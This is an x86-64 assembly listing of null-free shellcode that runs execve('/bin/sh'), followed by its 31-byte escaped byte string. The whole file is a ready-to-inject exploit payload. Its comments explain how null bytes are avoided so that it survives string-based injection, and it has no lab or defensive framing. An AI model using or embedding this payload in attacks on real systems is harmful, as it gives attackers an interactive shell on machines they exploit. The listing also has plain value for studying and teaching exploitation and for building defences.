; null-free shellcode
section .text
    global _start

_start:
    ; execve("/bin/sh", ["/bin/sh", NULL], NULL)
    xor rsi, rsi        ; zero out rsi (argv)
    push rsi            ; NULL terminator
    
    ; Push "/bin//sh" onto stack (8 bytes, null-free)
    mov rbx, 0x68732f2f6e69622f  ; "/bin//sh" in memory (little-endian)
    push rbx
    
    mov rdi, rsp        ; rdi = pointer to "/bin//sh"
    
    push rsi            ; NULL for argv[1]
    push rdi            ; argv[0] = "/bin//sh"
    mov rsi, rsp        ; rsi = argv
    
    xor rdx, rdx        ; rdx = NULL (envp)
    
    push 59
    pop rax             ; rax = 59 (sys_execve), avoid null bytes
    syscall

; Shellcode bytes (31 bytes): obtained via objdump
; \x48\x31\xf6\x56\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68
; \x53\x48\x89\xe7\x56\x57\x48\x89\xe6\x48\x31\xd2
; \x6a\x3b\x58\x0f\x05
